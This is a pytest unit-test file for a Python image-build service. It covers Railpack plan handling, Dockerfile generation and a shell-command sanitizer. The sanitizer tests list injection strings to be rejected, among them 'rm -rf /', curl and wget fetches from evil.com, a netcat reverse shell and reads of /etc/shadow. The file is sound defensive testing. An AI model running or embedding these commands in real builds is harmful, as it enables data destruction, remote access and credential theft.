"""
Unit tests for image_build_service.
Tests Railpack Frontend pattern integration and Dockerfile generation.
"""

import json
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock, patch

import pytest

from src.services.image_build_service import (
    ImageBuildError,
    ImageBuildService,
    RailpackPrepareResult,
    ServiceConfig,
)


class TestRailpackPrepare:
    """Test _railpack_prepare() method."""

    @pytest.fixture
    def service(self):
        """Fresh service instance."""
        return ImageBuildService()

    @pytest.fixture
    def service_config(self):
        """Sample service configuration."""
        return ServiceConfig(
            name="test-service",
            source_dir=".",
            build_command="npm run build",
            start_command="npm start",
            exposed_port=3000,
        )

    @pytest.mark.asyncio
    async def test_railpack_prepare_success(self, service, service_config, tmp_path):
        """Railpack prepare succeeds and returns plan JSON."""
        source_path = tmp_path / "source"
        source_path.mkdir()

        plan_json = {
            "stages": [{"image": "node:20-slim", "commands": ["npm ci", "npm run build"]}],
            "start_command": "npm start",
        }

        with patch("asyncio.create_subprocess_exec") as mock_exec:
            mock_process = AsyncMock()
            mock_process.returncode = 0
            mock_process.communicate = AsyncMock(return_value=(b"", b""))
            mock_exec.return_value = mock_process

            # Mock the temp file with plan JSON
            with patch("tempfile.NamedTemporaryFile") as mock_temp:
                mock_file = MagicMock()
                mock_file.__enter__ = MagicMock(return_value=mock_file)
                mock_file.__exit__ = MagicMock(return_value=False)
                mock_file.name = str(tmp_path / "plan.json")
                mock_temp.return_value = mock_file

                # Write the plan JSON to the temp file path
                Path(mock_file.name).write_text(json.dumps(plan_json))

                result = await service._railpack_prepare(
                    source_path=source_path,
                    service_config=service_config,
                )

        assert result.success is True
        assert result.plan_json == plan_json
        assert result.error_message is None

    @pytest.mark.asyncio
    async def test_railpack_prepare_command_failure(self, service, service_config, tmp_path):
        """Railpack prepare fails with non-zero exit code."""
        source_path = tmp_path / "source"
        source_path.mkdir()

        with patch("asyncio.create_subprocess_exec") as mock_exec:
            mock_process = AsyncMock()
            mock_process.returncode = 1
            mock_process.communicate = AsyncMock(return_value=(b"", b"Error: unsupported project type"))
            mock_exec.return_value = mock_process

            with patch("tempfile.NamedTemporaryFile") as mock_temp:
                mock_file = MagicMock()
                mock_file.__enter__ = MagicMock(return_value=mock_file)
                mock_file.__exit__ = MagicMock(return_value=False)
                mock_file.name = str(tmp_path / "plan.json")
                mock_temp.return_value = mock_file

                result = await service._railpack_prepare(
                    source_path=source_path,
                    service_config=service_config,
                )

        assert result.success is False
        assert result.error_message == "Error: unsupported project type"
        assert result.plan_json is None

    @pytest.mark.asyncio
    async def test_railpack_prepare_not_installed(self, service, service_config, tmp_path):
        """Railpack not installed returns appropriate error."""
        source_path = tmp_path / "source"
        source_path.mkdir()

        with patch("asyncio.create_subprocess_exec") as mock_exec:
            mock_exec.side_effect = FileNotFoundError("railpack not found")

            with patch("tempfile.NamedTemporaryFile") as mock_temp:
                mock_file = MagicMock()
                mock_file.__enter__ = MagicMock(return_value=mock_file)
                mock_file.__exit__ = MagicMock(return_value=False)
                mock_file.name = str(tmp_path / "plan.json")
                mock_temp.return_value = mock_file

                result = await service._railpack_prepare(
                    source_path=source_path,
                    service_config=service_config,
                )

        assert result.success is False
        assert "not installed" in result.error_message
        assert result.plan_json is None

    @pytest.mark.asyncio
    async def test_railpack_prepare_invalid_json(self, service, service_config, tmp_path):
        """Railpack returns invalid JSON."""
        source_path = tmp_path / "source"
        source_path.mkdir()

        with patch("asyncio.create_subprocess_exec") as mock_exec:
            mock_process = AsyncMock()
            mock_process.returncode = 0
            mock_process.communicate = AsyncMock(return_value=(b"", b""))
            mock_exec.return_value = mock_process

            with patch("tempfile.NamedTemporaryFile") as mock_temp:
                mock_file = MagicMock()
                mock_file.__enter__ = MagicMock(return_value=mock_file)
                mock_file.__exit__ = MagicMock(return_value=False)
                mock_file.name = str(tmp_path / "plan.json")
                mock_temp.return_value = mock_file

                # Write invalid JSON
                Path(mock_file.name).write_text("not valid json {{{")

                result = await service._railpack_prepare(
                    source_path=source_path,
                    service_config=service_config,
                )

        assert result.success is False
        assert "Invalid JSON" in result.error_message
        assert result.plan_json is None

    @pytest.mark.asyncio
    async def test_railpack_prepare_plan_file_not_created(self, service, service_config, tmp_path):
        """Railpack succeeds but plan file not created."""
        source_path = tmp_path / "source"
        source_path.mkdir()

        with patch("asyncio.create_subprocess_exec") as mock_exec:
            mock_process = AsyncMock()
            mock_process.returncode = 0
            mock_process.communicate = AsyncMock(return_value=(b"", b""))
            mock_exec.return_value = mock_process

            with patch("tempfile.NamedTemporaryFile") as mock_temp:
                mock_file = MagicMock()
                mock_file.__enter__ = MagicMock(return_value=mock_file)
                mock_file.__exit__ = MagicMock(return_value=False)
                # Point to a non-existent file
                mock_file.name = str(tmp_path / "nonexistent.json")
                mock_temp.return_value = mock_file

                result = await service._railpack_prepare(
                    source_path=source_path,
                    service_config=service_config,
                )

        assert result.success is False
        assert "not created" in result.error_message


class TestPlanToDockerfile:
    """Test _plan_to_dockerfile() method."""

    @pytest.fixture
    def service(self):
        """Fresh service instance."""
        return ImageBuildService()

    @pytest.fixture
    def service_config(self):
        """Sample service configuration."""
        return ServiceConfig(
            name="test-service",
            source_dir=".",
            start_command="npm start",
            exposed_port=3000,
        )

    def test_plan_with_dockerfile_field(self, service, service_config):
        """Plan with dockerfile field returns it directly."""
        plan_json = {"dockerfile": "FROM node:20\nCMD npm start"}

        result = service._plan_to_dockerfile(plan_json, service_config)

        assert result == "FROM node:20\nCMD npm start"

    def test_plan_with_stages(self, service, service_config):
        """Plan with stages generates Dockerfile."""
        plan_json = {
            "stages": [{"image": "node:20-slim", "commands": ["npm ci", "npm run build"]}],
            "start_command": "npm start",
        }

        result = service._plan_to_dockerfile(plan_json, service_config)

        assert "FROM node:20-slim AS builder" in result
        assert "RUN npm ci" in result
        assert "RUN npm run build" in result
        assert "EXPOSE 3000" in result
        assert "Generated by FullRestore using Railpack" in result

    def test_plan_with_multiple_stages(self, service, service_config):
        """Plan with multiple stages generates multi-stage Dockerfile."""
        plan_json = {
            "stages": [
                {"image": "node:20-slim", "commands": ["npm ci"]},
                {"image": "node:20-alpine", "commands": ["npm run build"]},
            ],
            "start_command": "node server.js",
        }

        result = service._plan_to_dockerfile(plan_json, service_config)

        assert "FROM node:20-slim AS builder" in result
        assert "FROM node:20-alpine" in result
        assert 'CMD ["node", "server.js"]' in result

    def test_plan_empty_stages_uses_fallback(self, service, service_config):
        """Plan with no stages falls back to generic Dockerfile."""
        plan_json = {"stages": [], "start_command": "npm start"}

        result = service._plan_to_dockerfile(plan_json, service_config)

        assert "Generated by FullRestore (fallback Dockerfile)" in result

    def test_plan_uses_service_config_start_command(self, service, service_config):
        """Falls back to service_config start_command when plan doesn't have one."""
        plan_json = {
            "stages": [{"image": "node:20-slim", "commands": ["npm ci"]}],
            # No start_command in plan
        }

        result = service._plan_to_dockerfile(plan_json, service_config)

        assert 'CMD ["npm", "start"]' in result


class TestGenerateDockerfile:
    """Test _generate_dockerfile() method."""

    @pytest.fixture
    def service(self):
        """Fresh service instance."""
        return ImageBuildService()

    @pytest.fixture
    def service_config(self):
        """Sample service configuration."""
        return ServiceConfig(
            name="test-service",
            source_dir=".",
            start_command="npm start",
            exposed_port=3000,
        )

    @pytest.mark.asyncio
    async def test_uses_existing_dockerfile(self, service, service_config, tmp_path):
        """Returns existing Dockerfile if present."""
        repo_path = tmp_path / "repo"
        repo_path.mkdir()
        dockerfile = repo_path / "Dockerfile"
        dockerfile.write_text('FROM custom:image\nCMD ["run"]')

        result = await service._generate_dockerfile(repo_path, service_config)

        assert result == 'FROM custom:image\nCMD ["run"]'

    @pytest.mark.asyncio
    async def test_railpack_success_returns_generated_dockerfile(self, service, service_config, tmp_path):
        """Railpack success returns plan-based Dockerfile."""
        repo_path = tmp_path / "repo"
        repo_path.mkdir()

        plan_json = {
            "stages": [{"image": "node:20", "commands": ["npm ci"]}],
            "start_command": "npm start",
        }
        prepare_result = RailpackPrepareResult(success=True, plan_json=plan_json)

        with patch.object(service, "_railpack_prepare", return_value=prepare_result) as mock_prepare:
            result = await service._generate_dockerfile(repo_path, service_config)

        mock_prepare.assert_called_once()
        assert "FROM node:20 AS builder" in result
        assert "RUN npm ci" in result

    @pytest.mark.asyncio
    async def test_railpack_failure_returns_fallback(self, service, service_config, tmp_path):
        """Railpack failure returns fallback Dockerfile."""
        repo_path = tmp_path / "repo"
        repo_path.mkdir()

        prepare_result = RailpackPrepareResult(success=False, error_message="Railpack not installed")

        with patch.object(service, "_railpack_prepare", return_value=prepare_result):
            result = await service._generate_dockerfile(repo_path, service_config)

        assert "Generated by FullRestore (fallback Dockerfile)" in result

    @pytest.mark.asyncio
    async def test_plan_conversion_error_returns_fallback(self, service, service_config, tmp_path):
        """Plan conversion error returns fallback Dockerfile."""
        repo_path = tmp_path / "repo"
        repo_path.mkdir()

        prepare_result = RailpackPrepareResult(success=True, plan_json={"stages": [{"image": "node:20"}]})

        with (
            patch.object(service, "_railpack_prepare", return_value=prepare_result),
            patch.object(service, "_plan_to_dockerfile", side_effect=Exception("Conversion error")),
        ):
            result = await service._generate_dockerfile(repo_path, service_config)

        assert "Generated by FullRestore (fallback Dockerfile)" in result


class TestCheckRailpackAvailable:
    """Test check_railpack_available() method."""

    @pytest.fixture
    def service(self):
        """Fresh service instance."""
        return ImageBuildService()

    @pytest.mark.asyncio
    async def test_railpack_available(self, service):
        """Returns True when Railpack is installed."""
        with patch("asyncio.create_subprocess_exec") as mock_exec:
            mock_process = AsyncMock()
            mock_process.returncode = 0
            mock_process.communicate = AsyncMock(return_value=(b"0.17.1", b""))
            mock_exec.return_value = mock_process

            result = await service.check_railpack_available()

        assert result is True

    @pytest.mark.asyncio
    async def test_railpack_not_available(self, service):
        """Returns False when Railpack is not installed."""
        with patch("asyncio.create_subprocess_exec") as mock_exec:
            mock_exec.side_effect = FileNotFoundError("railpack not found")

            result = await service.check_railpack_available()

        assert result is False

    @pytest.mark.asyncio
    async def test_railpack_available_command_fails(self, service):
        """Returns False when railpack --version fails."""
        with patch("asyncio.create_subprocess_exec") as mock_exec:
            mock_process = AsyncMock()
            mock_process.returncode = 1
            mock_process.communicate = AsyncMock(return_value=(b"", b"error"))
            mock_exec.return_value = mock_process

            result = await service.check_railpack_available()

        assert result is False


class TestFallbackDockerfile:
    """Test _generate_fallback_dockerfile() method."""

    @pytest.fixture
    def service(self):
        """Fresh service instance."""
        return ImageBuildService()

    def test_generates_basic_dockerfile(self, service):
        """Generates fallback Dockerfile with correct structure."""
        config = ServiceConfig(
            name="test-app",
            start_command="npm start",
            build_command="npm run build",
            exposed_port=8080,
        )

        result = service._generate_fallback_dockerfile(config)

        assert "FROM node:20-slim AS builder" in result
        assert "RUN npm run build" in result
        assert "EXPOSE 8080" in result
        assert "fallback Dockerfile" in result

    def test_uses_default_commands(self, service):
        """Uses default commands when not specified."""
        config = ServiceConfig(
            name="test-app",
            exposed_port=3000,
        )

        result = service._generate_fallback_dockerfile(config)

        assert "RUN npm run build" in result
        assert 'CMD ["npm", "start"]' in result

    def test_sanitizes_dangerous_commands(self, service):
        """Rejects dangerous shell commands."""
        config = ServiceConfig(
            name="test-app",
            start_command="npm start; rm -rf /",
            exposed_port=3000,
        )

        with pytest.raises(ImageBuildError, match="dangerous pattern"):
            service._generate_fallback_dockerfile(config)


class TestRailpackPrepareResult:
    """Test RailpackPrepareResult dataclass."""

    def test_success_result(self):
        """Success result has plan_json and no error."""
        result = RailpackPrepareResult(
            success=True,
            plan_json={"stages": []},
        )

        assert result.success is True
        assert result.plan_json == {"stages": []}
        assert result.error_message is None

    def test_failure_result(self):
        """Failure result has error_message and no plan_json."""
        result = RailpackPrepareResult(
            success=False,
            error_message="Command failed",
        )

        assert result.success is False
        assert result.plan_json is None
        assert result.error_message == "Command failed"


class TestSanitizeShellCommand:
    """Test _sanitize_shell_command() security validation."""

    @pytest.fixture
    def service(self):
        """Fresh service instance."""
        return ImageBuildService()

    # Valid commands that should pass
    @pytest.mark.parametrize(
        "command",
        [
            "npm run build",
            "npm start",
            "npm ci",
            "npm install",
            "npx prisma generate",
            "yarn build",
            "yarn install",
            "pnpm build",
            "pip install -r requirements.txt",
            "python setup.py build",
            "python3 -m build",
            "go build",
            "cargo build --release",
            "make",
            "make build",
            "gradle build",
            "mvn package",
            "bundle install",
            "rake assets:precompile",
        ],
    )
    def test_allows_safe_commands(self, service, command):
        """Allows legitimate build commands."""
        result = service._sanitize_shell_command(command)
        assert result == command

    # Command injection patterns that should be rejected
    @pytest.mark.parametrize(
        "command,pattern_desc",
        [
            ("npm run build; rm -rf /", "semicolon command chaining"),
            ("npm run build && curl evil.com", "ampersand chaining"),
            ("npm run build | cat /etc/passwd", "pipe to read file"),
            ("npm run build `whoami`", "backtick command substitution"),
            ("npm run build $(id)", "dollar command substitution"),
            ("npm run build $HOME", "variable expansion"),
            ("npm run build > /etc/passwd", "redirect to system file"),
            ("npm run build < /etc/shadow", "read from system file"),
            ("npm run ../../../etc/passwd", "path traversal"),
            ("curl http://evil.com/script.sh", "curl network command"),
            ("wget http://evil.com/malware", "wget network command"),
            ("nc -e /bin/sh 10.0.0.1 4444", "netcat reverse shell"),
            ("/bin/bash -c 'evil'", "direct binary execution /bin"),
            ("/usr/bin/python3 -c 'evil'", "direct binary execution /usr"),
            ("cat /etc/passwd", "read /etc files"),
            ("echo > /dev/null", "write to /dev"),
            ("rm -rf /tmp/files", "destructive rm -rf"),
            ("chmod 777 /app", "chmod permission change"),
            ("chown root /app", "chown ownership change"),
        ],
    )
    def test_blocks_dangerous_patterns(self, service, command, pattern_desc):
        """Blocks command injection attempts: {pattern_desc}."""
        with pytest.raises(ImageBuildError, match="dangerous pattern"):
            service._sanitize_shell_command(command)

    # Unknown commands should be rejected
    @pytest.mark.parametrize(
        "command",
        [
            "evil_script build",
            "unknown_tool --help",
            "custom_binary arg1 arg2",
        ],
    )
    def test_blocks_unknown_commands(self, service, command):
        """Blocks commands not in allowlist."""
        with pytest.raises(ImageBuildError, match="not in the allowed list"):
            service._sanitize_shell_command(command)

    def test_case_insensitive_pattern_matching(self, service):
        """Dangerous patterns are matched case-insensitively."""
        with pytest.raises(ImageBuildError, match="dangerous pattern"):
            service._sanitize_shell_command("npm run build; CURL evil.com")

    def test_allows_simple_make_without_args(self, service):
        """Simple 'make' without arguments is allowed."""
        result = service._sanitize_shell_command("make")
        assert result == "make"


class TestPlanToDockerfileEdgeCases:
    """Additional edge cases for _plan_to_dockerfile()."""

    @pytest.fixture
    def service(self):
        return ImageBuildService()

    @pytest.fixture
    def service_config(self):
        return ServiceConfig(
            name="test-service",
            source_dir=".",
            exposed_port=3000,
        )

    def test_stage_without_image_uses_default(self, service, service_config):
        """Stage without image field uses node:20-slim default."""
        plan_json = {
            "stages": [{"commands": ["npm ci"]}],  # No image specified
            "start_command": "npm start",
        }

        result = service._plan_to_dockerfile(plan_json, service_config)

        assert "FROM node:20-slim AS builder" in result

    def test_stage_without_commands(self, service, service_config):
        """Stage without commands field works."""
        plan_json = {
            "stages": [{"image": "node:20"}],  # No commands
            "start_command": "npm start",
        }

        result = service._plan_to_dockerfile(plan_json, service_config)

        assert "FROM node:20 AS builder" in result
        assert "WORKDIR /app" in result
        assert "COPY . ." in result
        # No RUN commands expected

    def test_uses_default_start_command_when_none_specified(self, service):
        """Falls back to 'npm start' when no start command anywhere."""
        config = ServiceConfig(
            name="test-service",
            source_dir=".",
            exposed_port=3000,
            # No start_command
        )
        plan_json = {
            "stages": [{"image": "node:20", "commands": ["npm ci"]}],
            # No start_command in plan either
        }

        result = service._plan_to_dockerfile(plan_json, config)

        assert 'CMD ["npm", "start"]' in result

    def test_handles_complex_start_command(self, service, service_config):
        """Properly formats multi-word start command."""
        plan_json = {
            "stages": [{"image": "node:20", "commands": ["npm ci"]}],
            "start_command": "node dist/server.js --port 3000",
        }

        result = service._plan_to_dockerfile(plan_json, service_config)

        assert 'CMD ["node", "dist/server.js", "--port", "3000"]' in result

    def test_includes_service_name_in_comment(self, service, service_config):
        """Generated Dockerfile includes service name."""
        plan_json = {
            "stages": [{"image": "node:20", "commands": ["npm ci"]}],
            "start_command": "npm start",
        }

        result = service._plan_to_dockerfile(plan_json, service_config)

        assert "# Service: test-service" in result

    def test_missing_stages_key_uses_fallback(self, service, service_config):
        """Plan without 'stages' key falls back."""
        plan_json = {"start_command": "npm start"}  # No stages key at all

        result = service._plan_to_dockerfile(plan_json, service_config)

        assert "Generated by FullRestore (fallback Dockerfile)" in result


class TestGenerateDockerfileEdgeCases:
    """Additional edge cases for _generate_dockerfile()."""

    @pytest.fixture
    def service(self):
        return ImageBuildService()

    @pytest.mark.asyncio
    async def test_nested_source_dir(self, service, tmp_path):
        """Works with nested source directory."""
        repo_path = tmp_path / "repo"
        source_path = repo_path / "packages" / "api"
        source_path.mkdir(parents=True)
        dockerfile = source_path / "Dockerfile"
        dockerfile.write_text("FROM existing:image")

        config = ServiceConfig(
            name="api",
            source_dir="packages/api",  # Nested directory
            exposed_port=3000,
        )

        result = await service._generate_dockerfile(repo_path, config)

        assert result == "FROM existing:image"

    @pytest.mark.asyncio
    async def test_railpack_returns_null_plan_json(self, service, tmp_path):
        """Handles success=True but plan_json=None edge case."""
        repo_path = tmp_path / "repo"
        repo_path.mkdir()

        # Edge case: success=True but no plan_json
        prepare_result = RailpackPrepareResult(success=True, plan_json=None)

        with patch.object(service, "_railpack_prepare", return_value=prepare_result):
            config = ServiceConfig(name="test", source_dir=".", exposed_port=3000)
            result = await service._generate_dockerfile(repo_path, config)

        # Should fall back since plan_json is None
        assert "Generated by FullRestore (fallback Dockerfile)" in result


class TestCheckTrivyAvailable:
    """Test check_trivy_available() method."""

    @pytest.fixture
    def service(self):
        return ImageBuildService()

    @pytest.mark.asyncio
    async def test_trivy_available(self, service):
        """Returns True when Trivy is installed."""
        with patch("asyncio.create_subprocess_exec") as mock_subprocess:
            mock_process = AsyncMock()
            mock_process.returncode = 0
            mock_process.communicate = AsyncMock(return_value=(b"Version: 0.48.0", b""))
            mock_subprocess.return_value = mock_process

            result = await service.check_trivy_available()

        assert result is True

    @pytest.mark.asyncio
    async def test_trivy_not_available(self, service):
        """Returns False when Trivy is not installed."""
        with patch("asyncio.create_subprocess_exec") as mock_subprocess:
            mock_subprocess.side_effect = FileNotFoundError("trivy not found")

            result = await service.check_trivy_available()

        assert result is False

    @pytest.mark.asyncio
    async def test_trivy_command_fails(self, service):
        """Returns False when trivy --version fails."""
        with patch("asyncio.create_subprocess_exec") as mock_subprocess:
            mock_process = AsyncMock()
            mock_process.returncode = 1
            mock_process.communicate = AsyncMock(return_value=(b"", b"error"))
            mock_subprocess.return_value = mock_process

            result = await service.check_trivy_available()

        assert result is False


class TestServiceConfigValidation:
    """Test ServiceConfig model validation."""

    def test_default_values(self):
        """ServiceConfig has sensible defaults."""
        config = ServiceConfig(name="my-app")

        assert config.name == "my-app"
        assert config.source_dir == "."
        assert config.build_command is None
        assert config.start_command is None
        assert config.exposed_port == 8080
        assert config.env_vars == {}

    def test_custom_values(self):
        """ServiceConfig accepts custom values."""
        config = ServiceConfig(
            name="api",
            source_dir="backend",
            build_command="pip install .",
            start_command="python -m uvicorn main:app",
            exposed_port=8000,
            env_vars={"DEBUG": "false"},
        )

        assert config.source_dir == "backend"
        assert config.build_command == "pip install ."
        assert config.exposed_port == 8000
        assert config.env_vars == {"DEBUG": "false"}


class TestImageBuildServiceInitialization:
    """Test ImageBuildService initialization."""

    def test_default_initialization(self):
        """Service initializes with default settings."""
        service = ImageBuildService()

        assert service.use_trivy is True
        assert service.block_on_critical is True

    def test_custom_initialization(self):
        """Service accepts custom settings."""
        service = ImageBuildService(use_trivy=False, block_on_critical=False)

        assert service.use_trivy is False
        assert service.block_on_critical is False


class TestRailpackPrepareCommandConstruction:
    """Test that _railpack_prepare constructs correct command."""

    @pytest.fixture
    def service(self):
        return ImageBuildService()

    @pytest.mark.asyncio
    async def test_command_includes_correct_args(self, service, tmp_path):
        """Verifies railpack prepare command has correct arguments."""
        source_path = tmp_path / "source"
        source_path.mkdir()
        config = ServiceConfig(name="test", source_dir=".", exposed_port=3000)

        captured_cmd = None

        async def capture_subprocess(*args, **kwargs):
            nonlocal captured_cmd
            captured_cmd = args
            mock_process = AsyncMock()
            mock_process.returncode = 1
            mock_process.communicate = AsyncMock(return_value=(b"", b"test"))
            return mock_process

        with (
            patch("asyncio.create_subprocess_exec", side_effect=capture_subprocess),
            patch("tempfile.NamedTemporaryFile") as mock_temp,
        ):
            mock_file = MagicMock()
            mock_file.__enter__ = MagicMock(return_value=mock_file)
            mock_file.__exit__ = MagicMock(return_value=False)
            mock_file.name = str(tmp_path / "plan.json")
            mock_temp.return_value = mock_file

            await service._railpack_prepare(source_path, config)

        # Verify command structure
        assert captured_cmd[0] == "railpack"
        assert captured_cmd[1] == "prepare"
        assert captured_cmd[2] == "--plan-out"
        assert captured_cmd[3] == str(tmp_path / "plan.json")
        assert captured_cmd[4] == str(source_path)

    @pytest.mark.asyncio
    async def test_command_runs_in_source_directory(self, service, tmp_path):
        """Verifies command runs with correct cwd."""
        source_path = tmp_path / "source"
        source_path.mkdir()
        config = ServiceConfig(name="test", source_dir=".", exposed_port=3000)

        captured_kwargs = None

        async def capture_subprocess(*args, **kwargs):
            nonlocal captured_kwargs
            captured_kwargs = kwargs
            mock_process = AsyncMock()
            mock_process.returncode = 1
            mock_process.communicate = AsyncMock(return_value=(b"", b"test"))
            return mock_process

        with (
            patch("asyncio.create_subprocess_exec", side_effect=capture_subprocess),
            patch("tempfile.NamedTemporaryFile") as mock_temp,
        ):
            mock_file = MagicMock()
            mock_file.__enter__ = MagicMock(return_value=mock_file)
            mock_file.__exit__ = MagicMock(return_value=False)
            mock_file.name = str(tmp_path / "plan.json")
            mock_temp.return_value = mock_file

            await service._railpack_prepare(source_path, config)

        assert captured_kwargs["cwd"] == str(source_path)
